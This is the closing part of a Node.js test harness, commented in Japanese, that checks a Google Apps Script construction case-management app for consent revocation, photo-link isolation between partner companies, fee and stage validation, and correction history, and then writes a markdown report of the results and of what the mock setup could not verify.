  return '作成3回=すべて「この返信には案件があります」。割り当て2回=1行のまま（更新）';
});
await step('C-6a', '管理者→施工パートナーA', '同意を記録して再割り当て → 施工パートナーAに写真リンク。その後、管理者が同意を取り消す', '取り消し後、施工パートナーAの取得にも、パートナーのシートにも写真リンクが残らない（消去またはマスク）', async () => {
  const URLX = 'https://drive.google.com/drive/folders/FAKEfolderXexampleOnly';
  assert.equal((await adm('adminSetConsent', X_REPLY, true)).result.ok, true);
  assert.equal((await adm('adminAssign', X, PTN_A, '', '要', '')).result.photoShared, true);
  assert.equal((await zk('getMyCase', X)).result.photoFolderUrl, URLX);
  assert.equal((await adm('adminSetConsent', X_REPLY, false)).result.consent, false);
  assert.equal(String(masterRow(X)['顧客同意(共有)']), '');
  const got = (await zk('getMyCase', X)).result.photoFolderUrl, sh = partnerCases('a').find((r) => r['案件番号'] === X)['写真フォルダURL'];
  assert.ok(!got && !sh, `取り消し後も、施工パートナーAの取得=「${got}」、パートナーのシート=「${sh}」のまま`);
}, { finding: true, pending: true });
await step('C-6b', '管理者→施工パートナーA', '同意取り消しのあと、管理者が再割り当てすると写真リンクが消えるか（回避策の確認）', '再割り当てでパートナーのシートの写真リンクが空になる', async () => {
  assert.equal((await adm('adminAssign', X, PTN_A, '', '要', '')).result.ok, true);
  assert.equal(partnerCases('a').find((r) => r['案件番号'] === X)['写真フォルダURL'], '');
  assert.equal((await zk('getMyCase', X)).result.photoFolderUrl, '');
  return '再割り当てすると空になる（取り消しだけでは消えない）。個人情報（氏名等）は最初からパートナー側に存在しない';
});

await step('C-7a', '(コード＋模擬Drive記録)', '写真の共有方法：DriveApp の setSharing／addViewer／addEditor／公開設定の呼び出しがコードにあるか。模擬Driveの共有記録', '「リンクを知っている全員」にするコードがない。共有を付与・解除するコードの有無を報告', async () => {
  const calls = [...SRC_ALL.matchAll(/\.(setSharing|addViewer|addViewers|addEditor|addEditors|removeViewer|removeEditor|setAnyone\w*)\s*\(/g)].map((m) => m[1]);
  assert.ok(!calls.includes('setSharing') && !calls.some((c) => /Anyone/.test(c)), '公開設定の呼び出しあり: ' + calls);
  assert.deepEqual(W.A.mock.state.shares, [], '模擬Driveに共有の記録');
  return `共有系の呼び出し=${calls.length}件（${calls.join(',') || 'なし'}）。模擬Driveの共有記録=0件。フォルダは createFolder の既定（所有者のみ）のまま。「リンクを知っている全員」にするコードは無い。※実際のDriveの挙動は未検証`;
});
await step('C-7b', '(コード)', '担当パートナーにだけ写真を見せる仕組み（閲覧権限の付与）', '運用手順と画面の警告で「担当のGoogleアカウントだけに共有・リンクを知っている全員にはしない」と案内している', async () => {
  const html = readFileSync(new URL('../backend/google-apps-script/admin.html', import.meta.url), 'utf8');
  assert.ok(html.includes('リンクを知っている全員」には絶対にしない'), '管理画面に警告がない');
  return '割り当て画面に警告あり（Driveの共有設定で担当アカウントだけを指定／「リンクを知っている全員」にしない）。コードによる自動付与（addViewer）は無く、共有は管理者が手で行う。共有を誤っても、アプリは検知できない。※実際のDriveの挙動は未検証';
});
await step('C-7c', 'B(RPC)', '担当外のパートナーB／部外者に、案件Xの写真リンクが出ない（同意中・同意後を通して）', 'Bの取得・一覧・シートに、写真URLが含まれない', async () => {
  await adm('adminSetConsent', X_REPLY, true); await adm('adminAssign', X, PTN_A, '', '要', '');
  const bj = JSON.stringify([await ot('listMyCases'), await ot('getMyCase', X)]) + JSON.stringify(W.sheetRows(PARTNER_SHEETS.b, '担当案件')) + JSON.stringify(W.sheetRows(PARTNER_SHEETS.b, '回答'));
  assert.ok(!bj.includes('FAKEfolderX') && !bj.includes('drive.google.com/drive/folders/FAKEfolder0001'), 'Bに写真URL');
  const st = JSON.stringify([await rpc(page.stranger, '/rpc/partner/a', 'getMyCase', [X])]); assert.ok(!st.includes('FAKEfolder'));
  await adm('adminSetConsent', X_REPLY, false); await adm('adminAssign', X, PTN_A, '', '要', '');
  return '同意あり（共有中）のときも、Bの応答・Bのシート・部外者の応答に写真URLなし';
});

await step('C-3d', '管理者(RPC)', '報酬の二重作成', '2回目は拒否（1案件1報酬）', async () => {
  const cp = await adm('adminCompleted', X, ''); assert.equal(cp.result.ok, true, JSON.stringify(cp.result));
  const a = await adm('adminFeeCreate', X, ''); assert.equal(a.result.ok, true, JSON.stringify(a.result));
  const b = await adm('adminFeeCreate', X, ''); assert.equal(b.result.ok, false);
  const n = W.sheetRows('sheet1', '報酬台帳').filter((r) => String(r['案件ID']) === X).length; assert.equal(n, 1);
  const f = W.sheetRows('sheet1', '報酬台帳').find((r) => String(r['案件ID']) === X);
  const rate = Number(W.A.props.FEE_RATE); assert.equal(Number(f['報酬額(税抜)']), Math.round(Number(masterRow(X)['成約金額']) * rate)); assert.equal(Number(f['成約金額(税抜)']), Number(masterRow(X)['成約金額']));
  return `1行のみ。2回目は「${b.result.message}」。報酬 = 成約金額 520,000円 × ${rate} = ${Math.round(Number(masterRow(X)['成約金額']) * rate)}円（設定どおり）`;
});

await step('C-8a', 'パートナーA(RPC)', '完了報告・終了した案件を、パートナーが訂正する', '拒否される', async () => {
  for (const [fn, a] of [['submitQuote', [caseNo, 1, '']], ['updateProgress', [caseNo, '工事中', '訂正']], ['markComplete', [caseNo, '', '訂正']], ['answerFeasibility', [caseNo, '対応不可', '訂正']], ['setSchedule', [caseNo, jst(30), '', '']]]) { const r = await zk(fn, ...a); assert.equal(r.ok, false, fn); }
  return '見積・進捗・完了・回答・日程の訂正はすべて拒否（管理者へ連絡＝報告のみ可）';
});
await step('C-8b', '管理者(RPC)', '完了後の案件の訂正：専用の訂正（adminCorrect）で、理由が必須・履歴に 変更前／変更後／誰が／いつ／なぜ が残る', '訂正専用の関数があり、理由なしは拒否、理由つきは履歴5項目が残る。通常の成約・見積の関数では上書きできない', async () => {
  const fns = [...W.adminPublic].filter((n) => /訂正|correct|amend|revise/i.test(n));
  assert.ok(fns.length, '訂正専用の関数なし。完了後でも adminWon／adminQuote で金額を上書きでき、履歴の理由は固定文言');
  const direct = await adm('adminWon', caseNo, 500000, '直接上書き'); assert.equal(direct.result.ok, false, '通常の成約関数で上書きできた');
  const noWhy = await adm(fns[0], caseNo, '成約金額', 500000, ''); assert.equal(noWhy.result.ok, false, '理由なしで訂正できた');
  const why = '金額の入力ミスを訂正（架空）';
  const r = await adm(fns[0], caseNo, '成約金額', 500000, why); assert.equal(r.result.ok, true, JSON.stringify(r.result));
  const h = W.sheetRows('sheet1', '判断履歴').filter((x) => String(x['対象ID']) === caseNo && /訂正/.test(String(x['項目']))).pop();
  assert.ok(h && String(h['変更前']) === '480000' && String(h['変更後']) === '500000' && h['変更者'] && h['日時'] && String(h['理由']).includes(why), JSON.stringify(h));
  return `${fns[0]}：理由なしは拒否／通常の成約関数での上書きは拒否／履歴＝「${h['項目']}」${h['変更前']}→${h['変更後']}／${h['変更者']}／${h['日時']}／理由「${h['理由']}」`;
}, { finding: true, pending: true });
await step('C-8c', '管理者(RPC)', '成約金額を訂正したとき、すでにある報酬台帳が追随する（または「要再計算」で警告する）', '報酬が新しい成約金額で再計算される／警告が出る', async () => {
  const f = W.sheetRows('sheet1', '報酬台帳').find((x) => String(x['案件ID']) === caseNo);
  assert.ok(Number(f['成約金額(税抜)']) === 500000 || String(f['要再計算']).trim(), `案件の成約金額=${masterRow(caseNo)['成約金額']} なのに、報酬台帳の成約金額=${f['成約金額(税抜)']}・要再計算=「${f['要再計算']}」のまま`);
  return `報酬台帳：成約金額(税抜)=${f['成約金額(税抜)']}／報酬額(税抜)=${f['報酬額(税抜)']}／要再計算=「${f['要再計算']}」`;
}, { finding: true, pending: true });

await step('C-9b', '管理者(RPC)', '手順飛ばし：成約の前に「施工完了」「報酬作成」', '拒否される', async () => {
  const b = await adm('adminCases'); const stage = (n) => b.result.items.find((x) => x.no === n).stage;
  // lostNo は失注。seed の B 用案件（MAT-20261205-001）は段階が空の状態で確認する
  const T = 'MAT-20261205-001';
  const a1 = await adm('adminCompleted', T, ''), a2 = await adm('adminFeeCreate', T, '');
  assert.equal(a1.result.ok, false); assert.equal(a2.result.ok, false);
  return `施工完了=「${a1.result.message}」／報酬作成=「${a2.result.message}」で拒否（段階=${stage(T) || '未設定'}）`;
});
await step('C-9c', '管理者(RPC)', '成約は、受け入れた見積を参照する（見積がない／金額が違う成約）', '見積のない成約・見積と違う金額の成約は拒否または要確認になる', async () => {
  const T = 'MAT-20261205-001';
  const r = await adm('adminWon', T, 123, '');
  assert.equal(r.result.ok, false, `見積が無い案件を、見積と無関係な金額（123円）で成約にできた。さらに既存の見積（${masterRow(X)['見積金額']}）と違う成約金額（${masterRow(X)['成約金額']}）でも成約にでき、見積との整合は照合されない`);
}, { finding: true, pending: true });
await step('C-9d', '管理者(RPC)', '段階の飛び越し（案件相談／施工側確認 → 報酬入金）', '拒否される（順番どおりのみ）', async () => {
  const T = 'MAT-20261205-001';
  const r = await adm('adminStage', T, '報酬入金', '');
  assert.equal(r.result.ok, false, '段階の遷移検証なし：成約・施工完了・請求を通らずに「報酬入金」にできた');
}, { finding: true, pending: true });
await step('C-9e', '(コード)', '成約→完了→報酬の整合：完了は成約が必須、報酬は成約金額×設定率、二重作成なし', '完了は成約が必須で、報酬は成約金額×FEE_RATE', async () => {
  const fe = W.sheetRows('sheet1', '報酬台帳').filter((x) => String(x['案件ID']) === caseNo).length; assert.equal(fe, 1);
  return '完了は「成約」の案件のみ（adminCompleted）、報酬は「成約金額」基準（見積基準ではない）・1案件1報酬。前の項目（C-3d・C-9b）で実行確認';
});

// ============================ 画面の最終確認（別ブラウザで再読み込み → 最終状態） ============================
await step('Z-1', '管理者(PC)／パートナーA(iPhone)', '最後に双方を再読み込みして、同じ最終状態か', '管理者: 施工完了＋報酬あり。施工パートナーA: 完了報告済み（終了扱い）', async () => {
  await adminOpen('cases'); const c = await page.admin.locator('.card', { hasText: caseNo }).first().innerText(); assert.match(c, /施工完了/);
  await shot('admin', 'final-cases');
  await toCase(); assert.match(await bodyText(page.partnerA), /この案件は終了しました|完了報告済み/);
  return '管理者=施工完了／施工パートナーA=終了表示。両者の最終状態が、同じサーバー上のデータから一致';
});
await step('Z-2', '(全ブラウザ)', 'ブラウザの JavaScript エラー', 'ページ内の未処理エラーなし', async () => { assert.deepEqual(consoleErrors, []); return 'なし'; });

// ============================ レポート ============================
const esc = (s) => String(s).replace(/\|/g, '＼|').replace(/\n/g, ' ');
const mark = (r) => (r.pass ? 'PASS' : r.finding ? (r.pending ? 'FAIL（アプリ側の不具合・管理側の修正待ち）' : 'FAIL（アプリ側の不具合）') : 'FAIL（検証側）');
const harnessFail = rows.filter((r) => !r.pass && !r.finding), findings = rows.filter((r) => !r.pass && r.finding), passed = rows.filter((r) => r.pass);
const md = [];
md.push('# 共有データの検証結果（管理者・施工パートナーA・別会社・部外者／別ブラウザ・別利用者）');
md.push('');
md.push(`実行日時：${new Date().toLocaleString('ja-JP', { timeZone: 'Asia/Tokyo' })}（JST）／サーバー：${BASE}（検証用・架空データ）`);
md.push('');
md.push('## 何をどう検証したか');
md.push('- 本物の Apps Script（管理用：Code／Review／Sales／Ai／AdminApp、パートナー用：PartnerApp＝会社ごとに別プロジェクト・別シート）を、Node の vm 上で、1つの共有メモリ上のスプレッドシート置き場に対して実行。');
md.push('- 画面は本物の `admin.html`／`partner.html`。`google.script.run` を、`/rpc/admin`・`/rpc/partner/(a|b)` へPOSTする差し替えにしただけ。サーバーは「末尾が _ でない関数」だけを呼べる（Apps Script と同じ規則）。');
md.push('- 呼び出しごとに `Session.getActiveUser().getEmail()` を、HttpOnlyクッキーのセッションの利用者に設定（同期処理。同時アクセスの取り違えも確認）。');
md.push('- ブラウザは別コンテキスト：管理者＝PC 1366x900（スクリーンショットは倍密度）／施工パートナーA＝iPhone 13／別会社＝Pixel 7（クッキー・localStorage は共有されない）。');
md.push('- すべて架空データ（example.com、555/0505555 の番号）。実在の会社・個人は使っていない。');
md.push('');
md.push(`## 結果の要約：全 ${rows.length} 項目 → PASS ${passed.length}／FAIL（検証側）${harnessFail.length}／FAIL（アプリ側の不具合）${findings.length}`);
md.push('');
md.push('| 手順 | 担当・端末 | 操作 | 期待 | 観測 | 結果 |');
md.push('|---|---|---|---|---|---|');
for (const r of rows) md.push(`| ${esc(r.id)} | ${esc(r.actor)} | ${esc(r.action)} | ${esc(r.expected)} | ${esc(r.observed)} | ${mark(r)} |`);
md.push('');
md.push('## アプリ側で見つかった問題（このハーネスでは直していない）');
if (!findings.length) md.push('なし'); else findings.forEach((r) => md.push(`- 手順 ${r.id}：${r.action}\n  - ${r.observed.replace(/^NG: /, '')}`));
md.push('');
md.push('## 確認できたこと（共有・隔離）');
md.push('- 管理者の操作（案件作成・割り当て・同意・取り込み・成約・報酬）と、施工パートナーAの操作（回答・現地確認日・見積・日程・進捗・完了）が、別ブラウザ・別利用者のあいだで、サーバー上の同じ案件データを通して反映された。ブラウザ側のストレージには案件データは無い。');
md.push('- 同意前は限定情報だけ（エリア・工種・建物・伏字済みの内容）。氏名・電話・メール・番地以下・会社名は、画面にも戻り値にも出ない。同意後も、これらはパートナーのアプリには出ない設計（連絡先は管理者が引き継ぎカードで人の手で渡す）。同意後は写真フォルダのリンクだけが追加される。');
md.push('- 別会社（パートナーB）は、Aの案件を一覧・取得・操作できない（別シート・別プロジェクト・本人確認の三重）。');
md.push('- 施工パートナーA・部外者・未ログインは、管理用の全関数・営業先・返信・AI・キューに触れない。非公開関数（末尾 _）も呼べない。');
md.push('- 完了報告後・終了状態の案件は、パートナーから変更できない。数式として解釈される入力（=HYPERLINK…）は文字列として保存される。');
md.push('');
md.push('## この検証では証明できないこと（正直な範囲）');
md.push('- **本物のGoogleログインは確かめていない**：ここでは「どの利用者か」をクッキーで決めている。本番の `Session.getActiveUser().getEmail()` が個人Gmail／Workspaceで本人のメールを返すか、「実行＝アクセスしたユーザー」で動くかは未確認（READMEの「未確認の事項」）。');
md.push('- **本物の Apps Script のデプロイは確かめていない**：デプロイ設定（実行ユーザー・アクセス権）、スクリプトプロパティ、OAuthの承認画面、クォータ・実行時間制限、`google.script.run` の実際のシリアライズ（Date等は検査したが細部は未確認）。');
md.push('- **本物の Sheets の挙動・遅延・上限は確かめていない**：メモリ上の模擬。型変換（日付・数値・数式）は実機と細部が違いうる。同時編集・保護範囲・共有設定、パートナーがスプレッドシートを直接開いた場合に他社の行が見えるか（README「重要な制限」）は、会社ごとに別ファイルにする運用でしか防げない。');
md.push('- **本物のスマホは確かめていない**：iPhone 13／Pixel 7 の画面サイズ・ユーザーエージェントの再現であり、実機のSafari／Chrome・回線・ホーム画面追加・Googleアカウント切替の挙動は未確認。');
md.push('- **Gmail・Drive・メール通知**は模擬（送信は存在しない）。Driveの共有権限・写真リンクの閲覧可否は未確認。');
md.push('- 残りの確認は、オーナーの実環境（実デプロイ＋実アカウント＋実機）で行う。');
md.push('');
md.push('## スクリーンショット');
md.push(`保存先：\`${SHOTS}/\`（管理者PCは倍密度、スマホは端末の標準）`);
writeFileSync(REPORT, md.join('\n') + '\n');
console.log(`\n結果: PASS ${passed.length} / FAIL(検証側) ${harnessFail.length} / FAIL(アプリ側) ${findings.length}  →  ${REPORT}`);
await browser.close(); await server.close();
process.exit(harnessFail.length ? 1 : 0);
